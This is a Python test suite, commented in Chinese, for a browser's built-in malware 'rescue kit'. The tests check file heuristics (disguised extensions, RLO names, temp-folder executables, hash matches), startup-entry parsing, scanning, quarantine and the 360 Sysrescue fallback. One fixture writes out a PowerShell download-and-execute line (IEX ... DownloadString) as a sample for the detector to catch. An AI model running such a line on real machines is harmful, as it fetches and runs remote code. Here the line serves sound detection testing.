# -*- coding: utf-8 -*-
"""
内置急救箱（v1.7.0）测试
覆盖：杀软盘点 / 单文件判定 / 启动项判定 / 内置扫描 / 隔离 / 报告 / 360 拉起 / 接线
"""
import io
import json
import os
import shutil
import sys
import tempfile

sys.stdout = io.TextIOWrapper(sys.stdout.buffer, encoding="utf-8", errors="replace")
ROOT = r"D:\SafeBrowse"
sys.path.insert(0, ROOT)

from browser import settings
from shield import rescue

PASS = 0
FAIL = 0


def check(name, cond, detail=""):
    global PASS, FAIL
    if cond:
        PASS += 1
        print(f"[PASS] {name}")
    else:
        FAIL += 1
        print(f"[FAIL] {name}  {detail}")


TMP = os.path.join(ROOT, "_shots", "_rescue_test")
shutil.rmtree(TMP, ignore_errors=True)
os.makedirs(TMP, exist_ok=True)
_orig = {
    "LOG_DIR": settings.LOG_DIR,
    "QUARANTINE_DIR": settings.QUARANTINE_DIR,
    "BAD_HASH_FILE": getattr(settings, "BAD_HASH_FILE", ""),
}
settings.LOG_DIR = os.path.join(TMP, "logs")
settings.QUARANTINE_DIR = os.path.join(TMP, "quarantine")
settings.BAD_HASH_FILE = os.path.join(TMP, "bad_hashes.txt")
os.makedirs(settings.LOG_DIR, exist_ok=True)

# ============ 1. 杀软盘点 ============
print("\n--- 1. 杀软盘点 ---")

st = rescue.av_status()
check("av_status 返回四个字段",
      set(st) >= {"names", "count", "defender", "none"}, st)
check("count 与 names 一致", st["count"] == len(st["names"]), st)
check("none 与 count/defender 自洽",
      st["none"] == (not st["names"] and not st["defender"]), st)
check("本机现在没有登记杀软（预期）", st["names"] == [] or isinstance(st["names"], list))

# ============ 2. 单文件判定 ============
print("\n--- 2. 单文件判定 ---")


def mk(rel, data=b"", sub=""):
    d = os.path.join(TMP, "scan", sub) if sub else os.path.join(TMP, "scan")
    os.makedirs(d, exist_ok=True)
    p = os.path.join(d, rel)
    os.makedirs(os.path.dirname(p), exist_ok=True)
    with open(p, "wb") as f:
        f.write(data)
    return p


# 普通文本：不报
lv, why = rescue.check_file(mk("note.txt", b"hello"))
check("普通文本不报", lv == 0, (lv, why))

# 正常 exe 头 + exe 扩展名，但在普通目录：不报
lv, why = rescue.check_file(mk("setup.exe", b"MZ" + b"\x00" * 200, "progs"))
check("普通目录的 exe 不报", lv == 0, (lv, why))

# PE 头但扩展名是 pdf：改名伪装
lv, why = rescue.check_file(mk("invoice.pdf", b"MZ" + b"\x00" * 200))
check("PE 头 + pdf 扩展名 -> 确定有问题", lv == 2, (lv, why))
check("理由点明改名伪装", "改名伪装" in why, why)

# RLO 文件名
lv, why = rescue.check_file(mk("发票\u202egnp.exe", b"MZ" + b"\x00" * 200,
                              "temp"))
check("RLO 文件名 -> 确定有问题", lv == 2, (lv, why))

# 双扩展名
lv, why = rescue.check_file(mk("报告.pdf.exe", b"MZ" + b"\x00" * 200, "temp"))
check("双扩展名 -> 确定有问题", lv == 2, (lv, why))

# 临时目录里的新 exe -> 可疑
p_temp = mk("dropper.exe", b"MZ" + b"\x00" * 200, "temp")
lv, why = rescue.check_file(p_temp)
check("临时目录里的新 exe -> 可疑", lv == 1, (lv, why))

# 临时目录里的脚本：只看内容不看位置（安装器自带的 ps1 太多）
lv, why = rescue.check_file(mk("run.ps1", b"Write-Host hi", "temp"))
check("临时目录里的纯文本脚本不按位置报", lv == 0, (lv, why))

# 备份类扩展名带 MZ 头不报（用户自己改名备份的 exe）
lv, why = rescue.check_file(mk("game.exe.old", b"MZ" + b"\x00" * 200, "backup"))
check("备份扩展名不误判伪装", lv == 0, (lv, why))

lv, why = rescue.check_file(mk("db.bak", b"MZ" + b"\x00" * 200, "backup"))
check("备份扩展名不误判伪装（.bak）", lv == 0, (lv, why))

# 手机安装包带 zip 头，不该被当成脚本
lv, why = rescue.check_file(mk("app.apk", b"PK\x03\x04" + b"\x00" * 100, "apk"))
check("正常 apk 不报", lv == 0, (lv, why))

# 脚本里带下载执行特征
lv, why = rescue.check_file(mk("loader.ps1",
                              b"IEX (New-Object Net.WebClient).DownloadString('http://x')",
                              "docs"))
check("脚本含 DownloadString -> 可疑", lv == 1, (lv, why))

# 恶意 hash 命中
p_hash = mk("sample.bin.txt", b"malicious payload")
import hashlib
sha = hashlib.sha256(b"malicious payload").hexdigest()
with open(settings.BAD_HASH_FILE, "w", encoding="utf-8") as f:
    f.write(sha + "\n")
from shield import quarantine as q
q._HASH_CACHE["key"] = None
lv, why = rescue.check_file(mk("sample.exe", b"malicious payload", "progs"),
                            q.load_bad_hashes())
check("命中指纹库 -> 确定有问题", lv == 2, (lv, why))
check("理由指向指纹库", "指纹库" in why, why)

# ============ 3. 启动项判定 ============
print("\n--- 3. 启动项判定 ---")

cmd = '"C:\\Users\\x\\AppData\\Local\\Temp\\evil.exe" /run'
exe = rescue._exe_in_cmd(cmd)
check("能从带引号命令行里抠出路径", exe == r"C:\Users\x\AppData\Local\Temp\evil.exe", exe)

exe = rescue._exe_in_cmd(r"C:\Program Files\App\a.exe -silent")
check("不带引号也能抠出", exe == r"C:\Program Files\App\a.exe", exe)

exe = rescue._exe_in_cmd("")
check("空命令行返回空", exe == "", exe)

# 真读注册表（本机可能没有可疑项，只验证不抛异常、结构正确）
hits = rescue._scan_startup_registry()
check("Run 键扫描返回列表", isinstance(hits, list), type(hits))
if hits:
    check("命中的项都带 level 和 reason",
          all("level" in h and "reason" in h for h in hits), hits[:1])
else:
    check("本机 Run 键没有可疑项", True)

# ============ 4. 内置扫描 ============
print("\n--- 4. 内置扫描 ---")

# 把扫描范围收窄到我们自己造的目录，避免真去翻整台机器
_roots_orig = rescue._scan_roots
rescue._scan_roots = lambda mode: [(os.path.join(TMP, "scan"), 3)]
rescue._scan_startup_registry = lambda: []

res = rescue.builtin_scan("quick", budget=20)
check("扫描返回 ok", res["ok"] is True, res)
check("扫到了样本文件", res["scanned"] > 0, res["scanned"])

paths = [h["path"] for h in res["hits"]]
check("抓到 PE 伪装 pdf", any(p.endswith("invoice.pdf") for p in paths), paths)
check("抓到 RLO 文件名", any("\u202e" in p for p in paths), paths)
check("抓到临时目录 exe", any(p.endswith("dropper.exe") for p in paths), paths)
check("抓到指纹命中的样本", any(p.endswith("sample.exe") for p in paths), paths)
check("报告文件已生成", res["report"] and os.path.isfile(res["report"]), res["report"])

txt = open(res["report"], encoding="utf-8").read()
check("报告里有「确定」和「可疑」两种标记", "确定" in txt and "可疑" in txt)
check("报告里带 360 官网地址", "360.cn/jijiuxiang" in txt)
check("报告里声明不能替代杀软", "不能替代" in txt)

js = os.path.join(os.path.dirname(res["report"]), "rescue-latest.txt")
check("latest 报告固定名字", os.path.isfile(js), js)

# 时间预算：给 0.01 秒也必须能返回
t0 = __import__("time").time()
res_fast = rescue.builtin_scan("quick", budget=0.01)
check("预算极小时仍能安全返回", res_fast["ok"] is True and
      __import__("time").time() - t0 < 10, res_fast["ok"])

# ============ 5. 隔离 ============
print("\n--- 5. 隔离 ---")

p_drop = os.path.join(TMP, "scan", "temp", "dropper.exe")
check("隔离前文件在", os.path.isfile(p_drop))
res_q = rescue.builtin_scan("quick", budget=20, quarantine=True)
check("隔离模式返回隔离清单", isinstance(res_q["quarantine"], list), res_q["quarantine"])
check("只隔离确定有问题的，可疑的留在原地", os.path.isfile(p_drop),
      res_q["quarantine"])
check("隔离目录里有 .blocked", any(
    f.endswith(".blocked") for f in os.listdir(
        os.path.join(settings.QUARANTINE_DIR, "rescue"))
) if os.path.isdir(os.path.join(settings.QUARANTINE_DIR, "rescue")) else False)

# ============ 6. 360 急救箱 ============
print("\n--- 6. 360 急救箱 ---")

# 把 vendor 目录指到临时位置，模拟「没装」
settings.PROJECT_ROOT = os.path.join(TMP, "nope")
_glob_orig = rescue.glob.glob
rescue.glob.glob = lambda pat: []
exe = rescue.find_sysrescue()
check("没装时 find 返回空", exe == "", exe)
box = rescue.launch_sysrescue()
check("没装时返回官网地址", box["ok"] is False and "360.cn" in box["url"], box)
check("提示需要先下载", "下载" in box["detail"], box)

# 造一个假的 360 急救箱，验证能找到
vendor = os.path.join(TMP, "vendor")
os.makedirs(vendor, exist_ok=True)
fake_exe = os.path.join(vendor, "360Sysrescue.exe")
open(fake_exe, "wb").close()
settings.PROJECT_ROOT = TMP
rescue.glob.glob = _glob_orig
exe = rescue.find_sysrescue()
check("vendor 目录里的急救箱能被找到", exe == fake_exe, exe)

# ============ 7. 总入口 ============
print("\n--- 7. emergency 总入口 ---")

settings.PROJECT_ROOT = os.path.join(TMP, "nope")
settings.ENABLE_RESCUE_BOX = True
res = rescue.emergency("quick", budget=10)
check("emergency 返回 ok", res["ok"] is True, res)
check("包含扫描结果", res["scan"]["ok"] is True, res["scan"].get("ok"))
check("包含 360 状态", "sysrescue" in res and "ok" in res["sysrescue"])
check("摘要是一句话", isinstance(res["detail"], str) and len(res["detail"]) > 5,
      res["detail"])

settings.ENABLE_RESCUE_BOX = False
res = rescue.emergency("quick", budget=5)
check("开关关闭时直接跳过", res.get("skipped") is True, res)
settings.ENABLE_RESCUE_BOX = True

rescue._scan_roots = _roots_orig

# ============ 8. 配置与接线 ============
print("\n--- 8. 配置与接线 ---")

check("默认开启内置急救箱", settings.ENABLE_RESCUE_BOX is True)
check("默认不直接隔离", settings.RESCUE_QUARANTINE_HITS is False)
check("扫描预算有默认值", int(settings.RESCUE_SCAN_BUDGET) >= 10)

wd = open(os.path.join(ROOT, "shield", "watchdog.py"), encoding="utf-8").read()
check("熔断后零杀软会转急救箱", "rescue.emergency" in wd)
check("熔断侧先判断「没有任何杀软」", "av_status" in wd and "none" in wd)

ag = open(os.path.join(ROOT, "shield", "agent.py"), encoding="utf-8").read()
check("代打找不到杀软时拉 360", "launch_sysrescue" in ag)
check("代打找不到杀软时退到内置扫描", "builtin_scan" in ag)

dlg = open(os.path.join(ROOT, "browser", "settings_dialog.py"),
           encoding="utf-8").read()
check("设置页有急救箱开关", "cb_rescue" in dlg)
check("设置页有急救箱状态行", "lbl_rescue_state" in dlg)
check("设置页能立刻急救", "_run_rescue_now" in dlg)
check("设置页保存急救箱开关",
      "settings.ENABLE_RESCUE_BOX = self.cb_rescue.isChecked()" in dlg)
check("设置页写入 config", '"enable_rescue_box"' in dlg)

cfg = open(os.path.join(ROOT, "browser", "settings.py"), encoding="utf-8").read()
check("config 映射含急救箱", '"enable_rescue_box"' in cfg)

# ============ 清理 ============
settings.LOG_DIR = _orig["LOG_DIR"]
settings.QUARANTINE_DIR = _orig["QUARANTINE_DIR"]
settings.BAD_HASH_FILE = _orig["BAD_HASH_FILE"]
shutil.rmtree(TMP, ignore_errors=True)

print(f"\nRESULT {PASS}/{PASS + FAIL}")
if FAIL == 0:
    print("ALLPASS")
sys.exit(0 if FAIL == 0 else 1)
